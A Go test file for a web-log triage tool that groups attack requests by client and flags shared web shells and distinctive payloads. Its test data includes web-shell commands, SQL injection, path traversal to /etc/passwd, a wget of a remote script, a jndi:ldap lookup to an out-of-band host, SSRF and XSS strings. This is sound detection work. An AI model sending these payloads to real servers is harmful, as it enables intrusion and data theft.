package triage

import (
	"fmt"
	"slices"
	"testing"
	"time"
)

type visitRow struct {
	ip     string
	at     time.Duration
	target string
	status int
	kinds  []string
}

// runVisits learns the baseline from every row, then feeds the rows by
// client and time as the sorter does, one visit per client.
func runVisits(rows []visitRow) Report {
	slices.SortStableFunc(rows, func(a, b visitRow) int {
		if a.ip != b.ip {
			if a.ip < b.ip {
				return -1
			}
			return 1
		}
		return int(a.at - b.at)
	})
	b := NewBaseline()
	reqs := make([]row, len(rows))
	for i, v := range rows {
		r := request(i)
		r.IP, r.Time, r.Status, r.Size, r.Agent = v.ip, base.Add(v.at), v.status, 1800, "curl/8.5.0"
		r.Path, r.Query, _ = cut(v.target)
		reqs[i] = r
		b.Observe(r)
	}
	a := New(b, Options{})
	for i := 0; i < len(reqs); {
		j := i
		for j < len(reqs) && reqs[j].IP == reqs[i].IP {
			j++
		}
		signals := make([]signal, j-i)
		for k := range signals {
			signals[k].Kinds = rows[i+k].kinds
		}
		for k := i; k < j; k++ {
			b.Classify(&reqs[k])
		}
		a.Add(reqs[i:j], signals)
		a.FinishVisit()
		i = j
	}
	return a.Report()
}

func cut(target string) (string, string, bool) {
	for i := 0; i < len(target); i++ {
		if target[i] == '?' {
			return target[:i], target[i+1:], true
		}
	}
	return target, "", false
}

func groupsOf(r Report, rule string) []Rotation {
	var out []Rotation
	for _, g := range r.Rotations {
		if g.Rule == rule {
			out = append(out, g)
		}
	}
	return out
}

// One web shell in an upload folder used from a second address a day later.
func TestSharedShellAcrossDays(t *testing.T) {
	const shell = "/wp-content/uploads/2026/11/cache.php"
	use := func(ip string, at time.Duration, status int) []visitRow {
		var rows []visitRow
		for i, cmd := range []string{"id", "whoami", "uname%20-a"} {
			rows = append(rows, visitRow{ip, at + time.Duration(i)*10*time.Second, shell + "?c=" + cmd, status, nil})
		}
		return rows
	}
	day := 24 * time.Hour
	g := groupsOf(runVisits(append(use("147.45.112.3", 0, 200), use("147.45.113.77", day+time.Minute, 200)...)), "SHARED-SHELL")
	if len(g) != 1 || !slices.Equal(g[0].Addresses, []string{"147.45.112.3", "147.45.113.77"}) || g[0].Severity != high {
		t.Fatalf("%+v", g)
	}
	popular := append(use("147.45.112.3", 0, 200), use("147.45.113.77", day, 200)...)
	for i := 0; i < rareClients; i++ {
		popular = append(popular, visitRow{fmt.Sprintf("192.0.2.%d", i+1), time.Duration(i) * time.Hour, shell, 200, nil})
	}
	for name, rows := range map[string][]visitRow{
		"a week and a day apart": append(use("147.45.112.3", 0, 200), use("147.45.113.77", 8*day, 200)...),
		"a popular script":       popular,
		"no response body":       append(use("147.45.112.3", 0, 404), use("147.45.113.77", day, 404)...),
		"outside an upload folder": {
			{"147.45.112.3", 0, "/index.php?c=id", 200, nil}, {"147.45.113.77", day, "/index.php?c=id", 200, nil},
		},
	} {
		if g := groupsOf(runVisits(rows), "SHARED-SHELL"); len(g) != 0 {
			t.Errorf("%s: %+v", name, g)
		}
	}
	// A matching request makes any script a candidate.
	rows := []visitRow{{"147.45.112.3", 0, "/inc/x.php?cmd=whoami", 200, []string{"cmd-injection"}}, {"147.45.113.77", day, "/inc/x.php?cmd=id", 200, []string{"cmd-injection"}}}
	if g := groupsOf(runVisits(rows), "SHARED-SHELL"); len(g) != 1 {
		t.Errorf("matching requests: %+v", g)
	}
}

func TestSharedSpecificAttack(t *testing.T) {
	// sqlmap marks its payloads with a token generated for each run.
	const payload = "/search?q=%27%20AND%200x71786a7a71%3D0x71786a7a71--%20"
	sqli := []string{"sqli"}
	two := []visitRow{{"198.51.100.4", 0, payload, 404, sqli}, {"203.0.113.9", 3 * 24 * time.Hour, payload, 200, sqli}}
	if g := groupsOf(runVisits(two), "SHARED-ATTACK"); len(g) != 1 || len(g[0].Addresses) != 2 || g[0].Severity != medium {
		t.Fatalf("%+v", g)
	}
	var campaign []visitRow
	for i := 0; i <= maxSharedAttack; i++ {
		campaign = append(campaign, visitRow{fmt.Sprintf("198.51.100.%d", i+1), time.Duration(i) * time.Hour, payload, 200, sqli})
	}
	for name, rows := range map[string][]visitRow{
		"no success":    {{"198.51.100.4", 0, payload, 404, sqli}, {"203.0.113.9", time.Hour, payload, 403, sqli}},
		"a campaign":    campaign,
		"a short query": {{"198.51.100.4", 0, "/a?q=%27--", 200, sqli}, {"203.0.113.9", time.Hour, "/a?q=%27--", 200, sqli}},
		// Unrelated scanners send the same public payloads.
		"a public payload": {{"198.51.100.4", 0, "/products/357?file=../../../../etc/passwd", 200, []string{"path-traversal"}},
			{"203.0.113.9", 24 * time.Hour, "/products/357?file=../../../../etc/passwd", 200, []string{"path-traversal"}}},
	} {
		if g := groupsOf(runVisits(rows), "SHARED-ATTACK"); len(g) != 0 {
			t.Errorf("%s: %+v", name, g)
		}
	}
}

func TestSpecificPayload(t *testing.T) {
	for target, want := range map[string]bool{
		"/x?cmd=wget%20http%3A%2F%2F45.61.137.9%2Fbins.sh":          true,  // a download server
		"/x?u=${jndi:ldap://k3x9q2w7zz1m4p8r6t0v.oast.example/a}":   true,  // an out-of-band host
		"/search?q=%27%20AND%200x71786a7a71%3D0x71786a7a71--%20":    true,  // a per-run marker
		"/products/357?file=../../../../etc/passwd":                 false, // a public payload
		"/search?q=%27%20OR%201%3D1--%20":                           false,
		"/proxy?url=http://169.254.169.254/latest/meta-data/":       false, // the cloud metadata address
		"/proxy?url=http://127.0.0.1:8080/admin":                    false,
		"/x?q=%3Cscript%3Ealert(document.domain)%3C/script%3E":      false,
		"/s/5f2b9c7e1a3d4b6c8e0f1a2b3c4d5e6f?file=../../etc/passwd": false, // a token in the path is the page
	} {
		path, query, _ := cut(target)
		if got := specificPayload(path, query); got != want {
			t.Errorf("%s: %v, want %v", target, got, want)
		}
	}
}
